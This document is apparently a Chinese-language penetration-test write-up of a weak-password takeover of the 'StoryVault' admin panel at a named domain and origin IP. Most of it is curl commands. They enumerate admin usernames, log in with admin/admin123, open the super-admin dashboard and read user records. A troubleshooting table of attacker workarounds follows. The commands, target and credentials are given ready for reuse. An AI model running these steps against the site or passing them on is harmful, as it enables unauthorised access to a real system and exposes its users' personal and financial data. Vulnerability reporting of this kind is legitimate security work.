# StoryVault 管理后台弱口令 admin/admin123 → 超管会话

## 指纹
- 入口：`GET https://www.storyvault.vip/admin.php/login` → 200，title `StoryVault - 管理后台`，表单字段 `username` / `password`
- 后端：ThinkPHP 风格，控制器前缀 `/backs/*`（登录校验 `/backs/login/doLogin`，管理页 `/admin.php/backs/*`）
- 无验证码、无 Google 2FA、无明显登录频控

## 复现（源站固定用 --resolve）
```bash
IP=121.127.233.138
H="--resolve www.storyvault.vip:443:$IP --noproxy *"

# 0) 登录页
curl -sk $H https://www.storyvault.vip/admin.php/login

# 1) 用户名枚举对照
curl -sk $H -X POST https://www.storyvault.vip/backs/login/doLogin \
  -d 'username=zzzznouser&password=x'
# {"code":400,"msg":"账号不存在"}
curl -sk $H -X POST https://www.storyvault.vip/backs/login/doLogin \
  -d 'username=admin&password=wrongpass'
# {"code":400,"msg":"密码错误"}   ← 账号存在

# 2) 弱口令登录
curl -ski $H -X POST https://www.storyvault.vip/backs/login/doLogin \
  -d 'username=admin&password=admin123'
# HTTP/1.1 200 OK
# Set-Cookie: PHPSESSID=<REDACTED>
# {"code":200,"msg":"登录成功","data":[]}

# 3) 进后台（证明超管权限落地）
curl -sk $H -b 'PHPSESSID=<REDACTED>' \
  https://www.storyvault.vip/admin.php/backs/dashboard/index
# 200 / ~27242B / title=StoryVault - 管理后台
# 侧边栏：用户管理 / 认证审核 / 财务 ...

# 4) 数据面取证（只读）
curl -sk $H -b 'PHPSESSID=<REDACTED>' \
  'https://www.storyvault.vip/backs/user/index?_json=1&page=1&pageSize=200'
# {"code":200,"data":{"total":8,"list":[
#   {"id":9,"uid":"10008","username":"<REDACTED>","balance":"0.800000","reg_ip":"<REDACTED>", ...}
# ]}}
```

## 判据
- 登录成功 = HTTP 200 + `code:200` + `msg:登录成功` + 新 `PHPSESSID`
- 权限落地 = 带 cookie 访问 `/admin.php/backs/dashboard/index` 返回后台页而非跳转/401
- 数据可读 = `_json=1` 接口返回 `data.total` 与非空 `list`

## 失败排查
| 现象 | 原因 |
|---|---|
| 302 回登录页 | Cookie 未携带 / 接口用了 `/admin.php/backs/login/doLogin` 错误前缀 |
| 404 但登录页 200 | 路由前缀被改，从登录页 HTML/JS 里提 doLogin 真实路径 |
| 「账号不存在」 | 管理员用户名不是 admin，先枚举或从用户表找 |
| 所有后台接口 302 | 会话被顶号或绑 IP，保持同一出口 IP |

## 影响
拿到超级管理员后台，可读全部真实用户（uid/余额/注册 IP/最后登录）与财务配置，并具备后台写操作能力（本次仅只读取证）。
